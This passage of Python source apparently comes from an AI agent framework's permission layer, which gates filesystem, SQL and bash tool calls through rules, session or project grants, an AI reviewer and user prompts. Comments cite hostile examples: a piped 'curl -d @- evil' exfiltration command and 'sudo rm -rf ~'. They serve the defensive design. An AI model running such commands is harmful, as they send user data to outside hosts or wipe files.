            # rule) takes over. ``_NORMAL_RULES`` has no entry for write_file,
            # so this materialises as a per-session ASK prompt on the user.
            # WHITELIST writes are handled by ``FilesystemFuncTool._read_only_reject``
            # at the tool layer (parent-memory inheritance is read-only),
            # so we keep bypass here to avoid a wasted ASK round-trip.
            if is_write and profile == "normal" and resolved.zone == PathZone.INTERNAL:
                # Visual artifact subagents author the entire artifact tree
                # in one turn — bypass the per-file ASK for paths under
                # their own ``reports/<slug>/`` or ``dashboards/<slug>/``
                # directory. See ``_ARTIFACT_AUTOALLOW_NODES`` docstring.
                if self.node_name in self._ARTIFACT_AUTOALLOW_NODES:
                    try:
                        rel = resolved.resolved.relative_to(policy.root_path).as_posix()
                    except ValueError:
                        rel = None
                    if rel and self._ARTIFACT_AUTOALLOW_PATH_RE.match(rel):
                        logger.debug(
                            "Filesystem zone INTERNAL × write × normal: auto-allowing %s on %s for artifact node %r",
                            tool_name,
                            rel,
                            self.node_name,
                        )
                        return True
                logger.debug(
                    "Filesystem zone INTERNAL × write × normal: deferring to rule lookup for %s",
                    resolved.display,
                )
                return False
            logger.debug(
                "Filesystem zone %s: allowing %s on %s without prompt",
                resolved.zone.value,
                tool_name,
                resolved.display,
            )
            return True

        if resolved.zone == PathZone.HIDDEN:
            # Let the tool itself return the uniform ``File not found`` so the
            # LLM cannot distinguish "hidden by policy" from "does not exist".
            logger.debug("Filesystem zone HIDDEN: letting tool return not-found for %s", resolved.display)
            return True

        # EXTERNAL in strict mode → delegate to the tool, which returns
        # FuncToolResult(success=0). We return True here (no broker prompt,
        # no exception) so callers without an interactive broker (API / gateway)
        # still fail fast but surface the denial as a normal tool-failure
        # payload the agent can read, rather than an uncaught exception.
        if policy.strict:
            logger.info(
                "Filesystem strict mode: delegating EXTERNAL access to tool for %s (tool=%s)",
                resolved.resolved,
                tool_name,
            )
            return True

        # EXTERNAL: force ASK, keyed by absolute path to prevent broad auto-approval.
        if self.non_interactive:
            profile = getattr(self.permission_manager, "active_profile", None) or "auto"
            logger.warning(
                "Non-interactive mode: external filesystem path %s requires confirmation under "
                "profile '%s'; raising PermissionDeniedException instead of prompting.",
                resolved.resolved,
                profile,
            )
            explanation = (
                "is outside the project root and requires user confirmation, "
                f"but this flow runs non-interactively under the '{profile}' profile."
            )
            raise PermissionDeniedException(
                f"PERMISSION_DENIED: filesystem path '{resolved.resolved}' {explanation}",
                tool_category=category,
                tool_name=pattern_name,
                model_message=f"PERMISSION_DENIED: filesystem path {resolved.raw!r} {explanation}",
            )

        # Dangerous profile in interactive mode: opt out of the EXTERNAL ASK
        # gate entirely. Workflow flows reach the ``non_interactive`` branch
        # above before this point, so the user's foreground ``/profile dangerous``
        # choice is the only thing that can land here.
        if profile == "dangerous":
            logger.debug(
                "Profile=dangerous: bypassing EXTERNAL ASK for %s on %s",
                tool_name,
                resolved.resolved,
            )
            return True

        cache_key = f"{category}.external::{resolved.resolved}"
        if self.permission_manager._session_approvals.get(cache_key):
            logger.debug("External path %s already approved for session", resolved.resolved)
            return True

        async with _get_permission_prompt_lock(self.broker):
            if self.permission_manager._session_approvals.get(cache_key):
                return True

            approved = await self._request_external_confirmation(tool_name, pattern_name, resolved.resolved)
            if not approved:
                logger.info("User rejected external filesystem access to %s", resolved.resolved)
                raise PermissionDeniedException(
                    f"User rejected external filesystem access to {resolved.resolved}",
                    tool_category=category,
                    tool_name=pattern_name,
                    user_declined=True,
                    model_message=f"User rejected external filesystem access to {resolved.raw!r}",
                )
            logger.info("User approved external filesystem access to %s", resolved.resolved)
            return True

    async def _request_external_confirmation(
        self,
        tool_name: str,
        pattern_name: str,
        abs_path: Path,
    ) -> bool:
        """Prompt the user for an EXTERNAL filesystem access.

        Approval is narrow: the ``a`` (always-allow) choice caches this exact
        absolute path, not the whole tool or category.
        """
        category = self.tool_registry.get(tool_name, "filesystem_tools")
        content = (
            "### External Filesystem Access\n\n"
            f"**Tool:** `{category}.{pattern_name}`\n"
            f"**Path:** `{abs_path}`  _(outside project root)_\n"
        )
        answers = await self.broker.request(
            [
                InteractionEvent(
                    title="Permission",
                    content=content,
                    choices={"y": "Allow (once)", "a": "Always allow (this path, session)", "n": "Deny"},
                    default_choice="n",
                )
            ]
        )
        choice = answers[0][0] if answers and answers[0] else ""

        if choice == "a":
            cache_key = f"external::{abs_path}"
            self.permission_manager.approve_for_session(category, cache_key)
            return True
        if choice == "y":
            return True
        return False

    # Read-only statement kinds that auto-allow under ``execute_sql``
    # regardless of profile (legacy path — the class-rule path resolves the
    # same set through ``classify_sql_kind``'s ``read`` class).
    _SQL_READONLY_KINDS = frozenset({SQLType.SELECT.value, SQLType.METADATA_SHOW.value, SQLType.EXPLAIN.value})

    # Fine-grained kinds folded back into their legacy ``SQLType`` value for
    # the no-ruleset path, so session buckets stay byte-compatible with
    # configs that predate ``sql_statements`` (e.g. ``execute_sql.ddl``, not
    # ``execute_sql.drop``).
    _SQL_LEGACY_KIND_MAP = {
        "create": SQLType.DDL.value,
        "alter": SQLType.DDL.value,
        "drop": SQLType.DDL.value,
        "truncate": SQLType.DDL.value,
        "replace": SQLType.INSERT.value,
    }

    async def _handle_sql_permission(self, context: Any, tool_name: str, pattern_name: str) -> bool:
        """Shared SQL permission gating for execution and read-only file exports.

        ``execute_sql`` is the unified SQL entry point, so a single static rule
        cannot express "reads auto-allow, writes ask, destructive statements
        always confirm". This gate classifies the statement into a fine-grained
        kind (``parse_sql_statement_kind``: ``insert`` / ``create`` / ``drop``
        / ...) and gates on the kind's class (:func:`classify_sql_kind`:
        read / write / destructive / unknown) via the effective config's
        ``sql_statements`` ruleset:

        * Coarse category rules stay authoritative: an explicit DENY defers so
          the main flow raises the standardized message; an explicit ALLOW
          (dangerous profile default, or a user ``db_tools/execute_sql: allow``
          rule) bypasses everything.
        * No ``sql_statements`` ruleset (legacy configs, bare
          ``PermissionConfig``) → original behavior: read-only statements
          auto-allow, everything else prompts with a per-SQLType session
          bucket.
        * Ruleset present → the class level decides. ALLOW passes (this is how
          ``auto`` runs INSERT/CREATE without prompting), DENY raises in-hook,
          ASK consults the project grant set (``.datus/config.yml``
          ``sql_allow``), then the per-kind session cache, then prompts with
          allow once / session / project / deny. Session and project grants
          are keyed by the concrete kind (``execute_sql.drop`` vs
          ``.truncate``) so one approval never cascades across kinds.

        A ``.sql`` file reference is resolved (same workspace-relative read as
        the tool) so the gate classifies the real statement — a read-only
        ``.sql`` file auto-allows instead of prompting. An unreadable file or
        unparseable text falls to kind ``unknown`` → ASK (fail safe). Only the
        first statement is classified; the tool layer's multi-statement
        rejection (``_validate_read_sql`` and the write/DDL validators) is the
        backstop for trailing statements.

        Returns ``True`` when the call has been fully handled, ``False`` to
        let the normal category-level permission check run (surfaces DENY /
        the standardized non-interactive raise).
        """
        from datus.utils.sql_utils import looks_like_sql_file_ref, parse_sql_statement_kind, read_workspace_sql_file

        if tool_name == "export_query" and self.client_only_workspace:
            raise PermissionDeniedException(
                "export_query requires server-side project files; this workspace lives on the client.",
                tool_category="db_tools",
                tool_name=tool_name,
            )

        raw_args = getattr(context, "tool_arguments", "{}")
        if isinstance(raw_args, str):
            try:
                json.loads(raw_args)
            except (json.JSONDecodeError, TypeError):
                # DBFuncTool.execute_sql is always wrapped by
                # trans_to_function_tool, whose malformed-JSON path repairs
                # the history and returns a retry error without executing SQL.
                # Let that no-execute path run instead of classifying an empty
                # fallback as UNKNOWN and prompting (or denying workflows).
                # The model's valid retry comes through this gate again and is
                # classified from the actual SQL before it can execute.
                logger.debug("Deferring malformed execute_sql arguments to tool recovery")
                return True

        args = self._parse_tool_args(context)
        if not isinstance(args, dict):
            return False
        sql = args.get("sql", "")
        if tool_name == "export_query":
            context._datus_export_sql_approval = None
        # Resolve a ``.sql`` file reference to its real (single) statement so the
        # kind detection below sees the SQL, not the path. On any read failure,
        # leave ``sql`` as-is → unknown → ASK (fail safe).
        if isinstance(sql, str) and looks_like_sql_file_ref(sql.lower() if tool_name == "export_query" else sql):
            try:
                if tool_name == "export_query":
                    from datus.utils.project_files import MAX_SQL_FILE_BYTES, ProjectFiles

                    root = str(Path(self.export_workspace_root or self.project_root or ".").resolve())
                    source_sql = sql
                    # An unreadable file cannot become an approved query merely
                    # by appearing after the gate returns.
                    context._datus_export_sql_approval = (root, source_sql, None)

                    def read_export_sql(path):
                        with ProjectFiles(Path(root)) as files:
                            if self.sql_file_allowed is not None:
                                return files.read_sql(path, MAX_SQL_FILE_BYTES, path_allowed=self.sql_file_allowed)[0]
                            return files.read_sql(path, MAX_SQL_FILE_BYTES)[0]

                    sql = await asyncio.to_thread(read_export_sql, sql.strip())
                    context._datus_export_sql_approval = (
                        root,
                        source_sql,
                        hashlib.sha256(sql.encode("utf-8")).hexdigest(),
                    )
                else:
                    if self.sql_file_allowed is not None:
                        sql = read_workspace_sql_file(
                            sql.strip(), self.project_root or ".", path_allowed=self.sql_file_allowed
                        )
                    else:
                        sql = read_workspace_sql_file(sql.strip(), self.project_root or ".")
            except Exception as e:
                logger.debug("execute_sql gate: could not resolve .sql file (%s); treating as UNKNOWN", e)
        # No dialect available at the hook layer; the keyword fallback in
        # ``parse_sql_statement_kind`` is enough to separate the classes.
        kind = parse_sql_statement_kind(sql, "") if isinstance(sql, str) else SQLType.UNKNOWN.value
        sql_class = classify_sql_kind(kind)

        if tool_name == "export_query":
            # Exports always consume read permission; the tool also verifies
            # the approved file digest and rejects non-read SQL.
            if sql_class != "read":
                kind, sql_class = SQLType.SELECT.value, "read"
            if (
                self.permission_manager.check_permission("db_tools", pattern_name, self.node_name)
                == PermissionLevel.DENY
            ):
                return False
            # An explicit execute_sql deny also covers this alternate read
            # entry point. Keep existing SQL grants and ASK behavior shared.
            pattern_name = "execute_sql"

        # Honour explicit coarse rules first — they are the escape hatches.
        permission = self.permission_manager.check_permission("db_tools", pattern_name, self.node_name)
        if permission == PermissionLevel.DENY:
            if tool_name == "export_query":
                raise PermissionDeniedException(
                    "PERMISSION_DENIED: SQL execution is denied; exporting query results is also denied.",
                    tool_category="db_tools",
                    tool_name=tool_name,
                )
            # Surface the standardized DENY raise via the main flow.
            return False
        if permission == PermissionLevel.ALLOW:
            # Explicit ALLOW rule or a permissive profile (e.g. dangerous).
            return True

        rules = getattr(self.permission_manager.get_effective_config(self.node_name), "sql_statements", None)
        if rules is None:
            # Legacy path (no per-class ruleset): reads auto-allow, everything
            # else prompts with the coarse SQLType bucket.
            return await self._handle_sql_permission_legacy(context, kind)

        level = rules.level_for_class(sql_class)
        if level == PermissionLevel.ALLOW:
            logger.debug("execute_sql %s (class %s): auto-allow by sql_statements", kind, sql_class)
            return True
        if level == PermissionLevel.DENY:
            profile = getattr(self.permission_manager, "active_profile", None) or "unknown"
            logger.warning("execute_sql %s (class %s) denied by sql_statements rules", kind, sql_class)
            raise PermissionDeniedException(
                (
                    f"PERMISSION_DENIED: SQL statement kind '{kind}' (class '{sql_class}') is "
                    f"blocked by the '{profile}' permission profile's sql_statements rules. "
                    f"Rewording the SQL will not change the outcome. The user can adjust "
                    f"`permissions.sql_statements` in agent.yml."
                ),
                tool_category="db_tools",
                tool_name=tool_name,
            )

        # ASK. A project-scope grant (``.datus/config.yml`` sql_allow or an
        # "allow (project)" prompt choice earlier this session) covering this
        # exact kind bypasses the confirmation.
        if self.permission_manager.has_project_sql_grant(kind):
            logger.debug("execute_sql %s bypassed by project grant", kind)
            return True

        # Bucket the session approval by the concrete kind so an "always
        # allow" only ever covers that one kind (e.g. approving a DROP never
        # green-lights a later TRUNCATE). Broad keys still honor a deliberate
        # wide approval (a prior un-bucketed ``db_tools.execute_sql`` or a
        # category wildcard).
        cache_keys = (f"db_tools.execute_sql.{kind}", "db_tools.execute_sql", "db_tools.*")

        def _session_approved() -> bool:
            return any(self.permission_manager._session_approvals.get(key) for key in cache_keys)

        if _session_approved():
            logger.debug("execute_sql %s already approved for session", kind)
            return True

        # Only actions that still need approval reach the reviewer. Explicit
        # project/session grants are checked first because they are stronger
        # authorization evidence and should not incur another model call.
        verdict, review_config = await self._review_ask_action(
            context=context,
            action_type="sql",
            action={
                "sql": sql,
                "datasource": args.get("datasource", ""),
                "database": args.get("database", ""),
                "min_rows": args.get("min_rows"),
                "max_rows": args.get("max_rows"),
                "statement_kind": kind,
                "statement_class": sql_class,
            },
            static_assessment={"level": "ask", "statement_kind": kind, "statement_class": sql_class},
            effective=self.permission_manager.get_effective_config(self.node_name),
        )
        if verdict is not None and verdict.can_auto_allow(review_config):
            logger.info(
                "execute_sql %s auto-allowed by AI reviewer (risk=%s confidence=%.2f)",
                kind,
                verdict.risk_level.value,
                verdict.confidence,
            )
            self._record_review(context, verdict, review_config, "auto_allowed")
            return True

        if self.non_interactive:
            profile = getattr(self.permission_manager, "active_profile", None) or "auto"
            detail = self._review_denial_detail(verdict, enabled=review_config.enabled)
            review_suffix = f" {detail}." if detail else ""
            raise PermissionDeniedException(
                (
                    f"PERMISSION_DENIED: SQL statement kind '{kind}' requires confirmation under "
                    f"the '{profile}' profile, but this flow is non-interactive.{review_suffix}"
                ),
                tool_category="db_tools",
                tool_name=tool_name,
            )

        async with _get_permission_prompt_lock(self.broker):
            if _session_approved():
                return True
            # The project choice is offered for every concrete kind — the user
            # opted into project-scope grants for destructive statements too —
            # but never for ``unknown``: persisting a grant that auto-allows
            # every future unparseable statement would be a blank cheque.
            offer_project = self.config_mutable and kind != SQLType.UNKNOWN.value
            choice = await self._request_sql_confirmation(
                sql,
                kind,
                sql_class,
                offer_project=offer_project,
                review_verdict=verdict,
                review_enabled=review_config.enabled,
            )
            if choice in ("y", "a") or (choice == "p" and offer_project):
                self._record_review(context, verdict, review_config, "user_approved")
            if choice == "y":
                logger.info("User approved execute_sql (%s, once)", kind)
                return True
            if choice == "a":
                self.permission_manager.approve_for_session("db_tools", f"execute_sql.{kind}")
                logger.info("User approved execute_sql kind %r for session", kind)
                return True
            if choice == "p" and offer_project:
                persisted = self.permission_manager.add_project_sql_allow(kind, self.project_root)
                # Session cache too, so later same-kind calls this session skip
                # the prompt without re-consulting the grant set.
                self.permission_manager.approve_for_session("db_tools", f"execute_sql.{kind}")
                logger.info(
                    "User granted project-level sql allow %r%s",
                    kind,
                    "" if persisted else " (disk write failed; session-only)",
                )
                return True
            logger.info("User rejected execute_sql (%s)", kind)
            raise PermissionDeniedException(
                f"User rejected execution of '{tool_name}'",
                tool_category="db_tools",
                tool_name=tool_name,
                user_declined=True,
            )

    async def _handle_sql_permission_legacy(self, context: Any, kind: str) -> bool:
        """Pre-``sql_statements`` gating, kept for configs without a ruleset.

        Reads auto-allow; everything else prompts via the generic
        ``_request_user_confirmation`` (allow once / session / deny — no
        project choice) with the session approval bucketed by the coarse
        ``SQLType`` value, exactly as before the per-class ruleset existed.
        The caller has already resolved coarse DENY/ALLOW rules.
        """
        if kind in self._SQL_READONLY_KINDS:
            logger.debug("execute_sql read-only (%s): auto-allow", kind)
            return True

        if self.non_interactive:
            return False

        sql_class = self._SQL_LEGACY_KIND_MAP.get(kind, kind)
        bucket_pattern = f"execute_sql.{sql_class}"
        cache_keys = (f"db_tools.{bucket_pattern}", "db_tools.execute_sql", "db_tools.*")

        def _session_approved() -> bool:
            return any(self.permission_manager._session_approvals.get(key) for key in cache_keys)

        if _session_approved():
            logger.debug("execute_sql %s already approved for session", sql_class)
            return True

        async with _get_permission_prompt_lock(self.broker):
            if _session_approved():
                return True
            # Pass the bucketed pattern as the cache key; deliberately omit
            # ``tool_name`` so "Always allow" caches ONLY ``db_tools.execute_sql.<type>``
            # and not the un-bucketed ``db_tools.execute_sql`` (which would cascade
            # across statement types).
            approved = await self._request_user_confirmation("db_tools", bucket_pattern, context)
            if not approved:
                logger.info("User rejected execute_sql (%s)", sql_class)
                raise PermissionDeniedException(
                    "User rejected execution of 'execute_sql'",
                    tool_category="db_tools",
                    tool_name="execute_sql",
                    user_declined=True,
                )
            logger.info("User approved execute_sql (%s)", sql_class)
            return True

    async def _request_sql_confirmation(
        self,
        sql: str,
        kind: str,
        sql_class: str,
        *,
        offer_project: bool,
        review_verdict: Optional["AutoReviewVerdict"] = None,
        review_enabled: bool = False,
    ) -> str:
        """Prompt for a SQL statement; returns the raw choice key ('' on cancel).

        Mirrors ``_request_bash_confirmation``: callers need the concrete
        choice to distinguish session from project grants.
        """
        profile = getattr(self.permission_manager, "active_profile", None) or "unknown"
        sql_text = sql if isinstance(sql, str) else str(sql)
        content = (
            f"### SQL Statement Permission\n\n"
            f"```sql\n{sql_text}\n```\n\n"
            f"**Statement:** `{kind}` (class: {sql_class})\n"
            f"**Reason:** '{sql_class}' statements require confirmation under the '{profile}' profile\n"
        )
        if review_verdict is not None:
            content += (
                f"**AI review:** `{review_verdict.risk_level.value}` risk, "
                f"`{review_verdict.user_authorization.value}` authorization — "
                f"{review_verdict.rationale}\n"
            )
        elif review_enabled:
            content += "**AI review:** unavailable or inconclusive — manual confirmation required\n"
        choices = {
            "y": "Allow (once)",
            "a": f"Allow '{kind}' (session)",
        }
        if offer_project:
            choices["p"] = f"Allow '{kind}' (project)"
        choices["n"] = "Deny"

        answers = await self.broker.request(
            [
                InteractionEvent(
                    title="SQL Permission",
                    content=content,
                    choices=choices,
                    default_choice="n",
                )
            ]
        )
        return answers[0][0] if answers and answers[0] else ""

    async def _handle_bash_permission(self, context: Any, tool_name: str, pattern_name: str) -> bool:
        """Command-level gating for ``bash_tools.bash`` calls.

        The coarse ``bash_tools.bash -> ASK`` rule cannot express "``git log``
        is fine, ``rm`` never is". This gate evaluates the ``command`` argument
        against the effective ``bash_commands`` ruleset (profile whitelist +
        user agent.yml rules + project ``.datus/config.yml`` allows — see
        ``bash_rules.evaluate_bash_command`` for the deny-first decision order).

        Chained commands (``a | b``, ``a && b``, ``a; b``, ``a || b``) are
        judged per sub-command by ``evaluate_bash_command``; ``decision.
        ask_segments`` carries EVERY sub-command that needs approval, and the
        prompt, the session cache and the project grants all operate on that
        whole set rather than on one representative.

        * DENY match → raise immediately, naming the matched pattern.
        * ALLOW match → bypass (no prompt).
        * ASK → bypasses when every sub-command is an ask-rule hit whose
          matched pattern carries an exact project grant
          (``.datus/config.yml`` ``bash_allow``); otherwise the session cache
          is checked (every sub-command must be covered), then the shared AI
          reviewer may auto-allow a confident low/medium-risk verdict.
          High/critical or inconclusive reviews require confirmation
          interactively and deny non-interactively. The prompt then offers up
          to four choices: allow once / allow (session) / allow (project) /
          deny. The project choice persists one pattern per sub-command to
          ``.datus/config.yml`` — so re-running the same chain in a later
          session no longer re-prompts — and is offered only when EVERY
          sub-command is a plain unmatched command or a PLUGIN-declared ask
          rule; never when any is a safety-ceiling ask (wrappers,
          metacharacters) or a user-authored ask rule (the user's own posture
          lives in agent.yml).

        Returns ``True`` when fully handled, ``False`` to defer to the normal
        category-level check (explicit category DENY, missing/empty ruleset,
        or unparseable arguments) — deferring keeps behavior byte-compatible
        with the legacy coarse path. Cross-reference: ``BashTool`` keeps its
        own ``allowed_patterns`` matcher as a legacy secondary gate.
        """
        args = self._parse_tool_args(context)
        if not isinstance(args, dict):
            return False
        command = args.get("command")
        if not isinstance(command, str) or not command.strip():
            return False

        # Respect an explicit category-level DENY — defer so the main flow
        # raises the standardized DENY message.
        if self.permission_manager.check_permission("bash_tools", pattern_name, self.node_name) == PermissionLevel.DENY:
            return False

        effective = self.permission_manager.get_effective_config(self.node_name)
        rules = getattr(effective, "bash_commands", None)
        if rules is None or rules.is_empty():
            # No command-level ruleset (e.g. dangerous profile) — legacy path.
            return False

        decision = evaluate_bash_command(command, rules)

        # When no bash rule matched and the ruleset never explicitly set a
        # ``default``, inherit the effective config's posture instead of
        # BashCommandRules' built-in ASK. Under normal/auto this is ASK either
        # way; under dangerous (default_permission=ALLOW) it keeps unmatched
        # commands flowing — a user adding a ``deny`` list to agent.yml must
        # not silently flip dangerous into ask-everything for bash. Safety
        # ceiling decisions are NOT affected (source=SAFETY, not DEFAULT).
        if decision.source == BashDecisionSource.DEFAULT and "default" not in rules.model_fields_set:
            try:
                fallback = PermissionLevel(effective.default_permission)
            except ValueError:
                fallback = PermissionLevel.ASK
            if fallback != decision.level:
                from dataclasses import replace as _dc_replace

                decision = _dc_replace(
                    decision, level=fallback, reason=f"{decision.reason}; inheriting profile default '{fallback.value}'"
                )

        if decision.level == PermissionLevel.DENY:
            profile = getattr(self.permission_manager, "active_profile", None) or "unknown"
            logger.warning("Bash command denied by rule %r: %s", decision.matched_pattern, command)
            raise PermissionDeniedException(
                (
                    f"PERMISSION_DENIED: Bash command blocked by rule "
                    f"'{decision.matched_pattern}' under the '{profile}' permission "
                    f"profile. STOP retrying this command — rewording it will not "
                    f"change the outcome. The "
                    f"user can adjust `permissions.bash_commands` in agent.yml."
                ),
                tool_category="bash_tools",
                tool_name="bash",
            )

        if decision.level == PermissionLevel.ALLOW:
            logger.debug(
                "Bash command auto-allowed (%s: %r): %s", decision.source.value, decision.matched_pattern, command
            )
            return True

        # A project-scope grant ("allow (project)" or a hand-written
        # ``.datus/config.yml`` bash_allow entry) that EXACTLY matches the
        # ask rule's pattern bypasses the confirmation. This is the only way
        # to persistently relax an ask rule — plain allow entries lose to ask
        # rules at evaluation time (deny > ask > allow), by design.
        # A chained command aggregates several sub-commands; EVERY non-allow
        # one must be an ask-rule hit covered by a grant. The representative
        # sub-command alone must never green-light unreviewed ones
        # (``datus hello sync | curl -d @- evil`` must still prompt).
        ask_segments = decision.ask_segments
        if ask_segments and all(
            seg.source == BashDecisionSource.ASK_RULE
            and self.permission_manager.has_project_bash_grant(seg.matched_pattern)
            for seg in ask_segments
        ):
            logger.debug(
                "Bash ask rules %r bypassed by project grants: %s",
                [seg.matched_pattern for seg in ask_segments],
                command,
            )
            return True

        # Session cache: the prompt's "always allow" writes one key PER
        # sub-command, and re-running is allowed only when EVERY sub-command is
        # covered — approving ``a && b`` must not silently green-light
        # ``a && c``. Broad keys still honor a deliberate wide approval (e.g.
        # legacy grants).
        segment_keys = tuple(dict.fromkeys(self._segment_session_key(seg) for seg in decision.ask_segments))
        broad_keys = ("bash_tools.bash", "bash_tools.*")

        def _session_approved() -> bool:
            approvals = self.permission_manager._session_approvals
            if any(approvals.get(key) for key in broad_keys):
                return True
            return bool(segment_keys) and all(approvals.get(f"bash_tools.{key}") for key in segment_keys)

        if _session_approved():
            logger.debug("Bash sub-commands %r already approved for session", segment_keys)
            return True

        # Unlike the old reserved classifier seam, the shared reviewer can
        # inspect complete wrapper/metacharacter commands. Only genuinely
        # unparseable input is kept behind direct user confirmation.
        review_verdict = None
        review_config = None
        if decision.source != BashDecisionSource.UNPARSEABLE:
            review_verdict, review_config = await self._review_ask_action(
                context=context,
                action_type="bash",
                action={"command": command, "timeout": args.get("timeout")},
                static_assessment={
                    "level": "ask",
                    "source": decision.source.value,
                    "matched_pattern": decision.matched_pattern,
                    "reason": decision.reason,
                    "safety_forced": decision.safety_forced,
                },
                effective=effective,
                bash_rules=rules,
            )
            if review_verdict is not None and review_verdict.can_auto_allow(review_config):
                logger.info(
                    "Bash command auto-allowed by AI reviewer (risk=%s confidence=%.2f): %s",
                    review_verdict.risk_level.value,
                    review_verdict.confidence,
                    command,
                )
                self._record_review(context, review_verdict, review_config, "auto_allowed")
                return True

        # Backwards-compatible injection seam used by existing embedders and
        # tests. Production construction now uses the shared reviewer above.
        if self.bash_classifier is not None and not self.non_interactive and not decision.safety_forced:
            try:
                legacy_verdict = await self.bash_classifier.classify(
                    command,
                    BashClassifierContext(cwd=self.project_root or ".", node_name=self.node_name),
                )
                if (
                    legacy_verdict is not None
                    and PermissionLevel(legacy_verdict.permission) == PermissionLevel.ALLOW
                    and legacy_verdict.confidence >= rules.classifier.confidence_threshold
                ):
                    logger.info(
                        "Bash command auto-allowed by legacy classifier (%.2f): %s",
                        legacy_verdict.confidence,
                        command,
                    )
                    return True
            except Exception as e:
                logger.warning("Bash classifier failed (%s); falling back to confirmation prompt", e)

        if self.non_interactive:
            profile = getattr(self.permission_manager, "active_profile", None) or "auto"
            detail = self._review_denial_detail(
                review_verdict,
                enabled=bool(review_config and review_config.enabled),
            )
            review_suffix = f" {detail}." if detail else ""
            raise PermissionDeniedException(
                (
                    f"PERMISSION_DENIED: Bash command requires confirmation ({decision.reason}) "
                    f"but this flow runs non-interactively under the '{profile}' profile."
                    f"{review_suffix}"
                ),
                tool_category="bash_tools",
                tool_name="bash",
            )

        async with _get_permission_prompt_lock(self.broker):
            if _session_approved():
                return True
            # Project persistence is offered for plain unmatched commands and
            # for PLUGIN-declared ask rules (third-party defaults the user may
            # relax per project). Never when ANY sub-command is a safety-ceiling
            # ask, and not for user-authored ask rules — the user's own posture
            # lives in their agent.yml, not behind a one-keypress override.
            offer_project = (
                self.config_mutable
                and bool(decision.ask_segments)
                and not any(seg.safety_forced for seg in decision.ask_segments)
                and all(
                    seg.source == BashDecisionSource.DEFAULT
                    or (
                        seg.source == BashDecisionSource.ASK_RULE
                        and self.permission_manager.is_plugin_ask_pattern(seg.matched_pattern)
                    )
                    for seg in decision.ask_segments
                )
            )
            try:
                choice = await self._request_bash_confirmation(
                    command,
                    decision,
                    offer_project=offer_project,
                    review_verdict=review_verdict,
                    review_enabled=bool(review_config and review_config.enabled),
                    timeout_seconds=rules.confirmation_timeout_seconds,
                )
            except TimeoutError as exc:
                raise PermissionDeniedException(
                    "Bash permission confirmation timed out. Proceed with an allowed alternative.",
                    tool_category="bash_tools",
                    tool_name="bash",
                ) from exc
            if choice in ("y", "a") or (choice == "p" and offer_project):
                # The reviewer flagged this (or could not decide) and the user
                # overrode it — record that so the tool action shows both the
                # verdict and who actually authorised the run.
                self._record_review(context, review_verdict, review_config, "user_approved")
            if choice == "y":
                logger.info("User approved bash command (once): %s", command)
                return True
            if choice == "a":
                self._approve_segments_for_session(segment_keys)
                logger.info("User approved bash sub-commands %r for session", segment_keys)
                return True
            if choice == "p" and offer_project:
                patterns = tuple(dict.fromkeys(self._segment_allow_pattern(seg) for seg in decision.ask_segments))
                failed = [
                    p for p in patterns if not self.permission_manager.add_project_bash_allow(p, self.project_root)
                ]
                # Session keys too, so later same-bucket calls this session
                # skip the prompt even though global_config already allows them.
                self._approve_segments_for_session(segment_keys)
                logger.info(
                    "User granted project-level bash allow %r%s",
                    list(patterns),
                    "" if not failed else f" (disk write failed for {failed}; session-only)",
                )
                return True
            logger.info("User rejected bash command: %s", command)
            raise PermissionDeniedException(
                "User rejected execution of bash command",
                tool_category="bash_tools",
                tool_name="bash",
                user_declined=True,
            )

    def _approve_segments_for_session(self, segment_keys: Tuple[str, ...]) -> None:
        """Record a session approval for every sub-command of one prompt."""
        for key in segment_keys:
            self.permission_manager.approve_for_session("bash_tools", key)

    @staticmethod
    def _segment_session_key(segment: BashSegmentDecision) -> str:
        """Session-approval key (sans category) for one sub-command.

        A safety-forced sub-command's bucket does NOT describe what actually
        runs — ``sudo ls`` and ``sudo rm -rf ~`` share the bucket ``sudo``, and
        ``bash -c <anything>`` shares ``bash``. Keying those on the verbatim
        sub-command keeps an approval from leaking onto a different command
        that happens to start the same way.
        """
        if segment.safety_forced:
            return f"bash::exact:{segment.command}"
        return f"bash::{segment.bucket}"

    @staticmethod
    def _segment_session_label(segment: BashSegmentDecision) -> str:
        """What a session grant on ``segment`` actually covers, for the label.

        Mirrors :meth:`_segment_session_key`: a safety-forced sub-command is
        granted verbatim, so showing its bucket (``sudo``) would promise the
        user far more than the grant delivers.
        """
        return segment.command if segment.safety_forced else segment.bucket

    def _segment_allow_pattern(self, segment: BashSegmentDecision) -> str:
        """Persistable ``bash_allow`` pattern for one sub-command.

        Ask-rule hits persist the EXACT matched pattern: the grant bypass in
        ``_handle_bash_permission`` checks strict equality with
        ``matched_pattern``, so suffixing ``:*`` onto a colon-free (exact)
        plugin pattern would persist a grant that never fires. Unmatched
        (DEFAULT) commands keep the prefix-widened bucket pattern, which takes
        effect through allow-rule evaluation instead.
        """
        if segment.source == BashDecisionSource.ASK_RULE and segment.matched_pattern:
            return segment.matched_pattern
        return self._bucket_to_allow_pattern(segment.bucket)

    @staticmethod
    def _bucket_to_allow_pattern(bucket: str) -> str:
        """Convert a session bucket into a persistable allow pattern.

        Plain buckets (``git push``, ``ls``) become prefix rules; a bucket
        that is already a rule pattern (contains ``:``) is used verbatim.
        """
        return bucket if ":" in bucket else f"{bucket}:*"

    def _format_bash_prompt_content(self, command: str, decision: BashRuleDecision) -> str:
        """Markdown body for the bash confirmation prompt.

        A single sub-command keeps the original one-reason layout. A chain
        lists EVERY sub-command that needs approval, so the user sees what the
        session/project grant actually covers instead of one representative.
        """
        header = f"### Bash Command Permission\n\n```bash\n{command}\n```\n\n"
        segments = decision.ask_segments
        if len(segments) <= 1:
            return f"{header}**Reason:** {decision.reason}\n"
        lines = "\n".join(f"{i}. {_inline_code(seg.command)} — {seg.reason}" for i, seg in enumerate(segments, start=1))
        return f"{header}**{len(segments)} sub-commands require confirmation:**\n\n{lines}\n"

    @staticmethod
    def _format_scope_label(labels: Tuple[str, ...], scope: str) -> str:
        """Choice label naming what a session/project grant will cover.

        Rendered as plain text by the TUI, so no markdown escaping here.
        """
        if len(labels) <= _MAX_LABELLED_SEGMENTS:
            quoted = ", ".join("'{}'".format(label) for label in labels)
            return f"Allow {quoted} ({scope})"
        return f"Allow all {len(labels)} sub-commands ({scope})"

    async def _request_bash_confirmation(
        self,
        command: str,
        decision: BashRuleDecision,
        *,
        offer_project: bool,
        timeout_seconds: float,
        review_verdict: Optional["AutoReviewVerdict"] = None,
        review_enabled: bool = False,
    ) -> str:
        """Prompt for a bash command; returns the raw choice key ('' on cancel).

        Unlike ``_request_user_confirmation`` (bool), callers need the concrete
        choice to distinguish session from project grants.
        """
        content = self._format_bash_prompt_content(command, decision)
